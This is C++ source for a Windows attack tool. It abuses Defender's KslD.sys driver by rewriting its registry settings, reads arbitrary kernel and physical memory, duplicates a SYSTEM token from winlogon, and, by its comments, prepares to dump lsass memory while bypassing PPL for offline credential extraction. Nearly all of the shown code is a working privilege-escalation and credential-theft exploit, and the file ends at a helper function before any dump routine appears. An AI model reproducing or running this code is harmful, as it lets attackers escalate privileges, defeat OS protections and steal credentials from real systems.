#define WIN32_LEAN_AND_MEAN
#define COBJMACROS
#include <Windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <objbase.h>
#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <string.h>
#include <intrin.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

#define DEVICE_PATH    L"\\\\.\\KslD"
#define IOCTL_KSLD     0x222044u
#define KSLD_SVC       L"KslD"
#define KSLD_REG_KEY   L"SYSTEM\\CurrentControlSet\\Services\\KslD"
// The service default loads wd\KslD.sys (81 KB, stricter ACL/checks).
// KslD.sys at the top-level System32\drivers path (325 KB) is the version
// that respects AllowedProcessName without an additional signature check.
#define KSLD_DRV_PATH  L"\\SystemRoot\\System32\\drivers\\KslD.sys"

static HANDLE g_dev = INVALID_HANDLE_VALUE;
static FILE* g_log = nullptr;
static uint64_t g_kernel_cr3 = 0;
static void logf_impl(const char* fmt, ...) {
    va_list ap; va_start(ap, fmt); vprintf(fmt, ap); va_end(ap);
    if (g_log) { va_start(ap, fmt); vfprintf(g_log, fmt, ap); va_end(ap); fflush(g_log); }
}
#define logf logf_impl


#pragma pack(push,1)
struct KslReadIn {
    uint32_t subcmd;
    uint32_t pad;
    uint64_t address;
    uint64_t rsize;
    uint32_t flags;
    uint32_t pad2;
};
static_assert(sizeof(KslReadIn) == 32, "");
struct KslRegsIn { uint32_t subcmd; uint32_t cpu_id; };
struct KslRegEntry { char name[8]; uint64_t value; };
#pragma pack(pop)

// flags=2: MM_COPY_MEMORY_VIRTUAL  — reads kernel virtual addresses
static bool ksld_virt_read(uint64_t va, void* dst, uint32_t size) {
    KslReadIn in = { 12, 0, va, (uint64_t)size, 2, 0 };
    DWORD r = 0;
    return !!DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, dst, size, &r, nullptr);
}
static uint64_t ksld_virt_read_u64(uint64_t va) {
    // Some driver versions only write 4 bytes for sub-16-byte reads.
    // Always read 16 bytes and memcpy the first 8 to avoid partial-write garbage.
    uint8_t buf[16] = {};
    bool ok = ksld_virt_read(va, buf, 16);
    uint64_t v = 0;
    memcpy(&v, buf, 8);
    return v;
}

// Two separate 4-byte virtual reads to reconstruct a uint64.
// Avoids dead-store-elimination garbage AND the PA > 4GB physical truncation bug:
// MmCopyMemory(virtual) handles high physical addresses correctly inside the kernel.
static uint64_t ksld_virt_read_u64_safe(uint64_t va) {
    uint32_t lo = 0, hi = 0;
    uint8_t lbuf[8], hbuf[8];
    SecureZeroMemory(lbuf, sizeof(lbuf));
    SecureZeroMemory(hbuf, sizeof(hbuf));
    DWORD r1 = 0, r2 = 0;
    KslReadIn in1 = { 12, 0, va,     4, 2, 0 };
    KslReadIn in2 = { 12, 0, va + 4, 4, 2, 0 };
    DeviceIoControl(g_dev, IOCTL_KSLD, &in1, 32, lbuf, 4, &r1, nullptr);
    DeviceIoControl(g_dev, IOCTL_KSLD, &in2, 32, hbuf, 4, &r2, nullptr);
    memcpy(&lo, lbuf, 4); memcpy(&hi, hbuf, 4);
    return ((uint64_t)hi << 32) | lo;
}

// Chunked virtual read of an arbitrary size using 512-byte blocks.
// Works around whatever address-range restriction limits small virtual reads.
static void ksld_virt_read_block(uint64_t va, void* dst, uint32_t size) {
    uint8_t* d = (uint8_t*)dst;
    while (size > 0) {
        uint32_t chunk = (size > 512) ? 512 : size;
        uint8_t tmp[512];
        SecureZeroMemory(tmp, chunk);
        DWORD r = 0;
        KslReadIn in = { 12, 0, va, chunk, 2, 0 };
        DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, tmp, chunk, &r, nullptr);
        memcpy(d, tmp, chunk);
        va += chunk; d += chunk; size -= chunk;
    }
}

// flags=1: MM_COPY_MEMORY_PHYSICAL — reads arbitrary physical addresses,
// bypasses PPL and all object-manager access checks
static bool ksld_phys_read(uint64_t pa, void* dst, uint32_t size) {
    KslReadIn in = { 12, 0, pa, (uint64_t)size, 1, 0 };
    DWORD r = 0;
    return !!DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, dst, size, &r, nullptr);
}
static uint64_t ksld_phys_read_u64(uint64_t pa) {
    uint8_t buf[16];
    SecureZeroMemory(buf, sizeof(buf));
    DWORD r = 0;
    KslReadIn in = { 12, 0, pa, 16, 1, 0 };
    DeviceIoControl(g_dev, IOCTL_KSLD, &in, 32, buf, 16, &r, nullptr);
    uint64_t v = 0; memcpy(&v, buf, 8);
    return v;
}

// 4-level page table walk using physical reads.
// cr3 = DirectoryTableBase from target EPROCESS+0x28.
// Returns physical address for the given virtual address, or 0 if not mapped.
static uint64_t virt_to_phys(uint64_t cr3, uint64_t va) {
    const uint64_t PHYS_MASK = 0x000FFFFFFFFFF000ULL;

    uint64_t pml4e = ksld_phys_read_u64((cr3 & PHYS_MASK) + ((va >> 39) & 0x1FF) * 8);
    if (!(pml4e & 1)) return 0;

    uint64_t pdpte = ksld_phys_read_u64((pml4e & PHYS_MASK) + ((va >> 30) & 0x1FF) * 8);
    if (!(pdpte & 1)) return 0;
    if (pdpte & 0x80) // 1 GB large page
        return (pdpte & 0x000FFFFFC0000000ULL) | (va & 0x3FFFFFFF);

    uint64_t pde = ksld_phys_read_u64((pdpte & PHYS_MASK) + ((va >> 21) & 0x1FF) * 8);
    if (!(pde & 1)) return 0;
    if (pde & 0x80) // 2 MB large page
        return (pde & 0x000FFFFFFFE00000ULL) | (va & 0x1FFFFF);

    uint64_t pte = ksld_phys_read_u64((pde & PHYS_MASK) + ((va >> 12) & 0x1FF) * 8);
    if (!(pte & 1)) return 0;

    return (pte & PHYS_MASK) | (va & 0xFFF);
}

// Read a uint64 at a kernel VA via physical page-table walk, bypassing virtual-read restrictions.
static uint64_t ksld_kern_read_u64(uint64_t va) {
    if (!g_kernel_cr3) return 0;
    uint64_t pa = virt_to_phys(g_kernel_cr3, va);
    if (!pa) return 0;
    return ksld_phys_read_u64(pa);
}

// Read 'size' bytes from kernel VA 'va' via physical reads.  Handles page boundaries.
static bool ksld_kern_read(uint64_t va, void* dst, uint32_t size) {
    if (!g_kernel_cr3) return false;
    uint8_t* d = (uint8_t*)dst;
    while (size) {
        uint64_t pa = virt_to_phys(g_kernel_cr3, va);
        if (!pa) { memset(d, 0, size); return false; }
        uint32_t page_off = (uint32_t)(pa & 0xFFF);
        uint32_t chunk    = 0x1000 - page_off;
        if (chunk > size) chunk = size;
        uint8_t page[0x1000] = {};
        if (!ksld_phys_read(pa & ~0xFFFULL, page, 0x1000)) { memset(d, 0, size); return false; }
        memcpy(d, page + page_off, chunk);
        va += chunk; d += chunk; size -= chunk;
    }
    return true;
}

static bool ksld_get_regs(uint8_t* out, uint32_t out_size) {
    KslRegsIn in = { 2, 0 };
    DWORD r = 0;
    return !!DeviceIoControl(g_dev, IOCTL_KSLD, &in, sizeof(in), out, out_size, &r, nullptr);
}

static uint64_t get_ntos_base_via_idt() {
    uint8_t regs_buf[512] = {};
    if (!ksld_get_regs(regs_buf, sizeof(regs_buf))) {
        logf("ksld_get_regs failed: %lu\n", GetLastError()); return 0;
    }
    uint64_t idtr = 0;
    for (int i = 0; i < 28; i++) {
        auto* e = (KslRegEntry*)(regs_buf + i * 16);
        if (strncmp(e->name, "idtr", 8) == 0) idtr = e->value;
        if (strncmp(e->name, "cr3",  8) == 0) g_kernel_cr3 = e->value;
    }
    logf("idtr: 0x%016llX  cr3: 0x%016llX\n",
         (unsigned long long)idtr, (unsigned long long)g_kernel_cr3);
    for (int i = 0; i < 28; i++) {
        auto* e = (KslRegEntry*)(regs_buf + i * 16);
        if (e->name[0]) logf("  reg[%d]: %.8s = 0x%016llX\n", i, e->name, (unsigned long long)e->value);
    }
    if (!idtr) { logf("idtr not found in regs\n"); return 0; }

    uint8_t idt[512] = {};
    if (!ksld_virt_read(idtr, idt, sizeof(idt))) {
        logf("IDT virt_read failed: %lu\n", GetLastError()); return 0;
    }

    uint64_t min_isr = 0;
    for (int i = 0; i < 32; i++) {
        uint8_t* e = idt + i * 16;
        uint16_t lo16, mid16; uint32_t hi32;
        memcpy(&lo16,  e + 0, 2);
        memcpy(&mid16, e + 6, 2);
        memcpy(&hi32,  e + 8, 4);
        uint64_t isr = (uint64_t)lo16 | ((uint64_t)mid16 << 16) | ((uint64_t)hi32 << 32);
        if (isr > 0xFFFF000000000000ULL && (!min_isr || isr < min_isr)) min_isr = isr;
    }
    if (!min_isr) { logf("no kernel ISR in IDT\n"); return 0; }
    logf("min_isr: 0x%016llX\n", (unsigned long long)min_isr);

    uint64_t scan = min_isr & ~0xFFFULL;
    for (int i = 0; i < 0x10000; i++, scan -= 0x1000) {
        uint8_t sig[2] = {};
        if (ksld_virt_read(scan, sig, 2) && sig[0] == 'M' && sig[1] == 'Z') {
            logf("ntos MZ at 0x%016llX (-%d pages)\n", (unsigned long long)scan, i);
            return scan;
        }
    }
    logf("ntos MZ scan failed\n");
    return 0;
}


static uint64_t resolve_ntos_export(uint64_t ntos_base, const char* sym) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ|FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf); if (!hm) return 0;
    auto* b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm); if (!b) return 0;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v,b+o,2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v,b+o,4); return v; };
    uint32_t pe=r32(0x3C), ns=r16(pe+6), osz=r16(pe+20), so=pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i=0;i<ns;i++) {
            uint32_t s=so+i*40,va=r32(s+12),vsz=r32(s+8),ro=r32(s+20);
            if (va<=rva&&rva<va+vsz) return ro+(rva-va);
        } return 0;
    };
    uint32_t eoff=rva2off(r32(pe+24+0x70));
    uint64_t result=0;
    if (eoff) {
        uint32_t nn=r32(eoff+24),of=rva2off(r32(eoff+28)),on_=rva2off(r32(eoff+32)),oo=rva2off(r32(eoff+36));
        for (uint32_t i=0;i<nn&&!result;i++) {
            uint32_t noff=rva2off(r32(on_+i*4));
            if (!noff||strcmp((const char*)(b+noff),sym)) continue;
            uint16_t ord; memcpy(&ord,b+oo+i*2,2);
            result=ntos_base+r32(of+ord*4);
        }
    }
    UnmapViewOfFile(b); return result;
}

static uint32_t resolve_pid_off(uint64_t ntos_base) {
    char sys[MAX_PATH]; GetSystemDirectoryA(sys, sizeof(sys));
    char path[MAX_PATH]; _snprintf_s(path, sizeof(path), _TRUNCATE, "%s\\ntoskrnl.exe", sys);
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ|FILE_SHARE_WRITE,
                            nullptr, OPEN_EXISTING, 0, nullptr);
    if (hf == INVALID_HANDLE_VALUE) return 0x440;
    HANDLE hm = CreateFileMappingA(hf, nullptr, PAGE_READONLY, 0, 0, nullptr);
    CloseHandle(hf); if (!hm) return 0x440;
    auto* b = (const uint8_t*)MapViewOfFile(hm, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hm); if (!b) return 0x440;

    auto r16 = [&](size_t o) { uint16_t v; memcpy(&v,b+o,2); return v; };
    auto r32 = [&](size_t o) { uint32_t v; memcpy(&v,b+o,4); return v; };
    uint32_t pe=r32(0x3C), ns=r16(pe+6), osz=r16(pe+20), so=pe+24+osz;
    auto rva2off = [&](uint32_t rva) -> uint32_t {
        for (uint32_t i=0;i<ns;i++) {
            uint32_t s=so+i*40,va=r32(s+12),vsz=r32(s+8),ro=r32(s+20);
            if (va<=rva&&rva<va+vsz) return ro+(rva-va);
        } return 0;
    };
    uint32_t eoff=rva2off(r32(pe+24+0x70));
    uint32_t nn=0,of=0,on_=0,oo=0;
    if (eoff) { nn=r32(eoff+24); of=rva2off(r32(eoff+28)); on_=rva2off(r32(eoff+32)); oo=rva2off(r32(eoff+36)); }

    uint32_t foff = 0;
    for (uint32_t i=0;i<nn;i++) {
        uint32_t noff=rva2off(r32(on_+i*4));
        if (!noff||strcmp((const char*)(b+noff),"PsGetProcessId")) continue;
        uint16_t ord; memcpy(&ord,b+oo+i*2,2); foff=rva2off(r32(of+ord*4)); break;
    }

    uint32_t pid_off = 0;
    for (int i=0; foff&&i<128; i++) {
        uint8_t b0=b[foff+i]; if (b0<0x40||b0>0x4F) continue;
        uint8_t op=b[foff+i+1]; if (op!=0x8B&&op!=0x89) continue;
        uint8_t mr=b[foff+i+2]; if ((mr>>6)!=2||(mr&7)==4) continue;
        uint32_t d; memcpy(&d,b+foff+i+3,4);
        if (d>=0x80&&d<=0x2000) { pid_off=d; break; }
    }
    UnmapViewOfFile(b);
    return pid_off;
}

static bool ep_scan_offsets(const uint8_t* buf, uint32_t bufsz,
                             uint32_t* out_pid_off, uint32_t* out_name_off) {
    for (uint32_t off = 0x80; off + 8 <= bufsz; off += 8) {
        uint64_t v; memcpy(&v, buf + off, 8);
        if (v != 4) continue;
        for (uint32_t n = off + 0x10; n + 8 <= bufsz && n <= off + 0x400; n++) {
            if (memcmp(buf + n, "System\0", 7) == 0) {
                *out_pid_off = off; *out_name_off = n; return true;
            }
        }
    }
    return false;
}

// Find a process by name in the kernel EPROCESS list.
// Returns PID on success (0 on failure).
// If out_ep is not null, also returns the kernel virtual address of the EPROCESS.
static DWORD find_named_process(uint64_t ntos_base, const char* target, uint64_t* out_ep) {
    uint64_t psip_kva = resolve_ntos_export(ntos_base, "PsInitialSystemProcess");
    if (!psip_kva) { logf("PsInitialSystemProcess not found\n"); return 0; }

    // Diagnose PA that virt_to_phys gives us for psip_kva
    {
        uint64_t pa = virt_to_phys(g_kernel_cr3, psip_kva);
        logf("psip_kva=0x%llX psip_PA=0x%llX\n",
             (unsigned long long)psip_kva, (unsigned long long)pa);
    }
    // Use 2x4-byte virtual reads to get sys_ep — avoids dead-store/PA-truncation
    uint64_t sys_ep = ksld_virt_read_u64_safe(psip_kva);
    logf("sys_ep(safe)=0x%llX\n", (unsigned long long)sys_ep);
    if (!sys_ep || (sys_ep >> 48) != 0xFFFF) {
        // Fallback: check if lower 16 bits of kernel range selector indicate valid pointer
        logf("sys_ep not a valid kernel addr, trying phys path\n");
        sys_ep = ksld_kern_read_u64(psip_kva);
        logf("sys_ep(phys)=0x%llX\n", (unsigned long long)sys_ep);
    }
    if (!sys_ep) { logf("kern_read psip failed\n"); return 0; }

    // Use virtual block read for EPROCESS data to avoid PA > 4GB physical limit
    uint8_t ep_buf[0x800] = {};
    ksld_virt_read_block(sys_ep, ep_buf, sizeof(ep_buf));
    // Verify we got something (check for all-zeros which means virtual read failed)
    bool ep_nonzero = false;
    for (int i = 0; i < 0x100; i++) if (ep_buf[i]) { ep_nonzero = true; break; }
    if (!ep_nonzero) {
        logf("virt_read SYSTEM EPROCESS returned zeros, trying phys\n");
        if (!ksld_kern_read(sys_ep, ep_buf, sizeof(ep_buf)))
            { logf("kern_read SYSTEM EPROCESS also failed\n"); return 0; }
    }

    uint32_t pid_off  = resolve_pid_off(ntos_base);
    uint32_t name_off = 0;
    bool valid_pid_off = (pid_off + 8 <= sizeof(ep_buf));
    if (valid_pid_off) {
        uint64_t v; memcpy(&v, ep_buf + pid_off, 8);
        valid_pid_off = (v == 4);
    }
    logf("pid_off=0x%X valid=%d\n", pid_off, (int)valid_pid_off);
    if (pid_off && pid_off + 8 <= sizeof(ep_buf)) {
        uint64_t pv = 0; memcpy(&pv, ep_buf + pid_off, 8);
        logf("ep_buf[0x%X]=0x%llX (expect 4)\n", pid_off, (unsigned long long)pv);
    }
    // Log first few 8-byte values to help find PID=4 manually
    for (uint32_t dbg = 0x80; dbg <= 0x500 && dbg + 8 <= (uint32_t)sizeof(ep_buf); dbg += 8) {
        uint64_t v = 0; memcpy(&v, ep_buf + dbg, 8);
        if (v == 4) logf("FOUND PID4 at offset 0x%X\n", dbg);
    }

    if (!valid_pid_off) {
        if (!ep_scan_offsets(ep_buf, sizeof(ep_buf), &pid_off, &name_off)) {
            logf("ep_scan_offsets failed\n"); return 0;
        }
    }

    if (!name_off) {
        for (uint32_t off = pid_off + 0x10; off + 8 <= sizeof(ep_buf); off++) {
            if (memcmp(ep_buf + off, "System\0", 7) == 0) { name_off = off; break; }
        }
        if (!name_off) { logf("name_off scan failed\n"); return 0; }
    }

    uint32_t flink_off = pid_off + 8;
    uint64_t ep = sys_ep;

    for (int iter = 0; iter < 512; iter++) {
        uint64_t flink = ksld_virt_read_u64_safe(ep + flink_off);
        if (!flink) break;
        uint64_t next_ep = flink - flink_off;
        if (!next_ep || next_ep == sys_ep) break;

        uint32_t pid  = (uint32_t)ksld_virt_read_u64_safe(next_ep + pid_off);
        char name[16] = {};
        // Read 8 bytes of name as two 4-byte virtual reads
        uint32_t nlo = 0, nhi = 0;
        {
            uint8_t lb[8], hb[8]; SecureZeroMemory(lb, 8); SecureZeroMemory(hb, 8);
            DWORD r1=0, r2=0;
            KslReadIn i1={12,0,next_ep+name_off,4,2,0}, i2={12,0,next_ep+name_off+4,4,2,0};
            DeviceIoControl(g_dev, IOCTL_KSLD, &i1, 32, lb, 4, &r1, nullptr);
            DeviceIoControl(g_dev, IOCTL_KSLD, &i2, 32, hb, 4, &r2, nullptr);
            memcpy(&nlo, lb, 4); memcpy(&nhi, hb, 4);
        }
        memcpy(name,     &nlo, 4);
        memcpy(name + 4, &nhi, 4);
        name[8] = '\0';

        if (_stricmp(name, target) == 0) {
            logf("%s found: pid=%u ep=0x%016llX\n", target, pid, (unsigned long long)next_ep);
            if (out_ep) *out_ep = next_ep;
            return (DWORD)pid;
        }
        ep = next_ep;
    }
    logf("%s not found in kernel walk\n", target);
    return 0;
}

static DWORD find_winlogon_pid(uint64_t ntos_base) {
    return find_named_process(ntos_base, "winlogon.exe", nullptr);
}

typedef NTSTATUS (NTAPI *FnNtQIP)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);

static bool get_nt_image_path(wchar_t* out, int max_chars) {
    auto fn = (FnNtQIP)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQueryInformationProcess");
    if (!fn) return false;
    BYTE buf[2*MAX_PATH+16] = {}; ULONG ret = 0;
    if (fn(GetCurrentProcess(), (PROCESSINFOCLASS)27, buf, (ULONG)sizeof(buf), &ret) != 0) return false;
    auto* us = (UNICODE_STRING*)buf;
    if (!us->Buffer || !us->Length) return false;
    int n = us->Length / 2; if (n >= max_chars) return false;
    wcsncpy_s(out, max_chars, us->Buffer, n); out[n] = 0;
    return true;
}

static void svc_stop_wait(const wchar_t* name) {
    SC_HANDLE hscm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hscm) return;
    SC_HANDLE hsvc = OpenServiceW(hscm, name, SERVICE_STOP | SERVICE_QUERY_STATUS);
    if (hsvc) {
        SERVICE_STATUS ss = {}; ControlService(hsvc, SERVICE_CONTROL_STOP, &ss);
        for (int i = 0; i < 20; i++) {
            Sleep(500); QueryServiceStatus(hsvc, &ss);
            if (ss.dwCurrentState == SERVICE_STOPPED) break;
        }
        CloseServiceHandle(hsvc);
    }
    CloseServiceHandle(hscm);
}

static bool svc_start(const wchar_t* name) {
    SC_HANDLE hscm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hscm) return false;
    SC_HANDLE hsvc = OpenServiceW(hscm, name, SERVICE_START);
    if (!hsvc) { CloseServiceHandle(hscm); return false; }
    BOOL ok = StartServiceW(hsvc, 0, nullptr);
    DWORD gle = GetLastError();
    CloseServiceHandle(hsvc); CloseServiceHandle(hscm);
    return ok || gle == ERROR_SERVICE_ALREADY_RUNNING;
}

static bool setup_driver(wchar_t* orig_allowed, int al_max,
                         wchar_t* orig_imgpath, int ip_max) {
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, KSLD_REG_KEY, 0, KEY_READ|KEY_WRITE, &hk) != ERROR_SUCCESS)
        { logf("RegOpenKeyExW failed: %lu\n", GetLastError()); return false; }

    DWORD type=0, sz=(DWORD)(al_max*sizeof(wchar_t));
    RegQueryValueExW(hk, L"AllowedProcessName", nullptr, &type, (LPBYTE)orig_allowed, &sz);
    logf("orig AllowedProcessName: %ls\n", orig_allowed);

    DWORD sz2=(DWORD)(ip_max*sizeof(wchar_t));
    RegQueryValueExW(hk, L"ImagePath", nullptr, &type, (LPBYTE)orig_imgpath, &sz2);
    logf("orig ImagePath: %ls\n", orig_imgpath);
    RegSetValueExW(hk, L"ImagePath", 0, REG_EXPAND_SZ,
                   (LPBYTE)KSLD_DRV_PATH, (DWORD)((wcslen(KSLD_DRV_PATH)+1)*sizeof(wchar_t)));
    logf("ImagePath set to 325KB KslD.sys\n");

    wchar_t nt_path[MAX_PATH] = {};
    if (!get_nt_image_path(nt_path, MAX_PATH))
        { logf("get_nt_image_path failed\n"); RegCloseKey(hk); return false; }
    logf("our NT path: %ls\n", nt_path);

    RegSetValueExW(hk, L"AllowedProcessName", 0, REG_SZ,
                   (LPBYTE)nt_path, (DWORD)((wcslen(nt_path)+1)*sizeof(wchar_t)));
    RegCloseKey(hk);
    logf("AllowedProcessName updated\n");

    // First try without restart — if driver re-reads registry on each Create, no restart needed.
    {
        HANDLE h = CreateFileW(DEVICE_PATH, GENERIC_READ|GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, 0, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            logf("KslD opened without restart\n");
            CloseHandle(h);
            // We opened it just to test; wmain will re-open.
            // No restart needed — return early.
            return true;
        }
        logf("direct open failed GLE=%lu — trying restart\n", GetLastError());
    }

    // Log service state before stop
    {
        SC_HANDLE hscm2 = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (hscm2) {
            SC_HANDLE hsvc2 = OpenServiceW(hscm2, KSLD_SVC, SERVICE_QUERY_STATUS);
            if (hsvc2) {
                SERVICE_STATUS ss2 = {};
                QueryServiceStatus(hsvc2, &ss2);
                logf("KslD state before stop: %lu\n", ss2.dwCurrentState);
                CloseServiceHandle(hsvc2);
            }
            CloseServiceHandle(hscm2);
        }
    }

    svc_stop_wait(KSLD_SVC); Sleep(500);

    // Log state after stop
    {
        SC_HANDLE hscm2 = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (hscm2) {
            SC_HANDLE hsvc2 = OpenServiceW(hscm2, KSLD_SVC, SERVICE_QUERY_STATUS);
            if (hsvc2) {
                SERVICE_STATUS ss2 = {};
                QueryServiceStatus(hsvc2, &ss2);
                logf("KslD state after stop: %lu\n", ss2.dwCurrentState);
                CloseServiceHandle(hsvc2);
            }
            CloseServiceHandle(hscm2);
        }
    }

    if (!svc_start(KSLD_SVC))
        { logf("svc_start KslD failed: %lu\n", GetLastError()); return false; }
    Sleep(1500);

    // Log state after restart
    {
        SC_HANDLE hscm2 = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
        if (hscm2) {
            SC_HANDLE hsvc2 = OpenServiceW(hscm2, KSLD_SVC, SERVICE_QUERY_STATUS);
            if (hsvc2) {
                SERVICE_STATUS ss2 = {};
                QueryServiceStatus(hsvc2, &ss2);
                logf("KslD state after restart: %lu\n", ss2.dwCurrentState);
                CloseServiceHandle(hsvc2);
            }
            CloseServiceHandle(hscm2);
        }
    }

    logf("KslD restarted\n");
    return true;
}

static void restore_driver(const wchar_t* orig_allowed, const wchar_t* orig_imgpath) {
    HKEY hk = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, KSLD_REG_KEY, 0, KEY_WRITE, &hk) != ERROR_SUCCESS) return;
    if (orig_allowed[0])
        RegSetValueExW(hk, L"AllowedProcessName", 0, REG_SZ,
                       (LPBYTE)orig_allowed, (DWORD)((wcslen(orig_allowed)+1)*sizeof(wchar_t)));
    if (orig_imgpath[0])
        RegSetValueExW(hk, L"ImagePath", 0, REG_EXPAND_SZ,
                       (LPBYTE)orig_imgpath, (DWORD)((wcslen(orig_imgpath)+1)*sizeof(wchar_t)));
    RegCloseKey(hk);
    svc_stop_wait(KSLD_SVC); svc_start(KSLD_SVC);
    logf("KslD restored\n");
}

static void enable_priv(const wchar_t* name) {
    HANDLE hTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES|TOKEN_QUERY, &hTok);
    if (!hTok) return;
    TOKEN_PRIVILEGES tp = {}; tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    LookupPrivilegeValueW(nullptr, name, &tp.Privileges[0].Luid);
    AdjustTokenPrivileges(hTok, FALSE, &tp, 0, nullptr, nullptr);
    CloseHandle(hTok);
}

static HANDLE get_system_token(DWORD target_pid) {
    if (target_pid) {
        HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, target_pid);
        if (hProc) {
            HANDLE hSrc = nullptr;
            if (OpenProcessToken(hProc, TOKEN_DUPLICATE|TOKEN_QUERY|TOKEN_ASSIGN_PRIMARY|TOKEN_IMPERSONATE, &hSrc) && hSrc) {
                HANDLE hPrim = nullptr;
                if (DuplicateTokenEx(hSrc, TOKEN_ALL_ACCESS, nullptr, SecurityImpersonation, TokenPrimary, &hPrim) && hPrim) {
                    logf("SYSTEM token from winlogon pid=%lu\n", target_pid);
                    CloseHandle(hSrc); CloseHandle(hProc); return hPrim;
                }
                CloseHandle(hSrc);
            }
            CloseHandle(hProc);
        }
        logf("direct token from pid=%lu failed (%lu), falling back\n", target_pid, GetLastError());
    }

    const wchar_t* targets[] = { L"winlogon.exe", L"services.exe", L"wininit.exe", nullptr };
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return nullptr;
    PROCESSENTRY32W pe = {}; pe.dwSize = sizeof(pe);
    HANDLE hResult = nullptr;
    if (Process32FirstW(hSnap, &pe)) {
        do {
            bool match = false;
            for (auto* t : targets) if (t && _wcsicmp(pe.szExeFile,t)==0) { match=true; break; }
            if (!match) continue;
            HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hProc) continue;
            HANDLE hSrc = nullptr;
            if (OpenProcessToken(hProc, TOKEN_DUPLICATE|TOKEN_QUERY|TOKEN_ASSIGN_PRIMARY|TOKEN_IMPERSONATE, &hSrc) && hSrc) {
                HANDLE hPrim = nullptr;
                if (DuplicateTokenEx(hSrc, TOKEN_ALL_ACCESS, nullptr, SecurityImpersonation, TokenPrimary, &hPrim) && hPrim) {
                    logf("SYSTEM token from %ls pid=%lu\n", pe.szExeFile, pe.th32ProcessID);
                    hResult = hPrim;
                }
                CloseHandle(hSrc);
            }
            CloseHandle(hProc);
            if (hResult) break;
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return hResult;
}

// Dump lsass memory to a raw file, bypassing PPL via physical page reads.
//
// Output format (KLSD):
//   [4]  magic  "KLSD"
//   [4]  version = 1
//   [4]  region_count
//   [4]  reserved
//   per region:
//     [8]  BaseAddress
//     [8]  RegionSize
//     [RegionSize] raw page data (zeroed for any page whose PA could not be resolved)
//
// Parse offline with pypykatz or a custom reader.

// Get the kernel EPROCESS VA for a process using the SystemExtendedHandleInformation trick.
// Opens a handle to the target, finds it in the system handle table, reads the kernel Object ptr.
static uint64_t get_eprocess_from_handle(DWORD target_pid) {
    typedef NTSTATUS(NTAPI* FnNtQSI)(ULONG, PVOID, ULONG, PULONG);
    auto NtQSI = (FnNtQSI)GetProcAddress(GetModuleHandleW(L"ntdll"), "NtQuerySystemInformation");
    if (!NtQSI) return 0;

    HANDLE hTarget = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, target_pid);
    if (!hTarget) { logf("get_eprocess: OpenProcess failed %lu\n", GetLastError()); return 0; }

    // SystemExtendedHandleInformation = 0x40
    // Header: [NumberOfHandles:8][Reserved:8] then array of 40-byte entries:
    //   [Object:8][UniqueProcessId:8][HandleValue:8][GrantedAccess:4]
    //   [CreatorBackTraceIndex:2][ObjectTypeIndex:2][HandleAttributes:4][Reserved:4]
    ULONG bufSz = 1 << 20;
    uint8_t* buf = nullptr;
    ULONG retSz = 0;
    for (;;) {
        buf = (uint8_t*)malloc(bufSz);
        if (!buf) break;
        NTSTATUS s = NtQSI(0x40, buf, bufSz, &retSz);
        if (s == (NTSTATUS)0xC0000004) { free(buf); buf = nullptr; bufSz <<= 1; continue; }
        if (s != 0) { free(buf); buf = nullptr; }
        break;
    }
    if (!buf) { CloseHandle(hTarget); return 0; }

    uint64_t ep = 0;
    uint64_t nHandles = 0; memcpy(&nHandles, buf, 8);
    uint64_t curPid = GetCurrentProcessId();
    uint64_t hVal   = (uint64_t)(ULONG_PTR)hTarget;

    for (uint64_t i = 0; i < nHandles; i++) {
        uint8_t* e = buf + 16 + i * 40;
        uint64_t obj, pid, hv;
        memcpy(&obj, e +  0, 8);
        memcpy(&pid, e +  8, 8);
        memcpy(&hv,  e + 16, 8);
        if (pid == curPid && hv == hVal) { ep = obj; break; }
    }
    free(buf);
    CloseHandle(hTarget);
    logf("get_eprocess_from_handle pid=%lu ep=0x%016llX\n",
         (unsigned long)target_pid, (unsigned long long)ep);
    return ep;
}

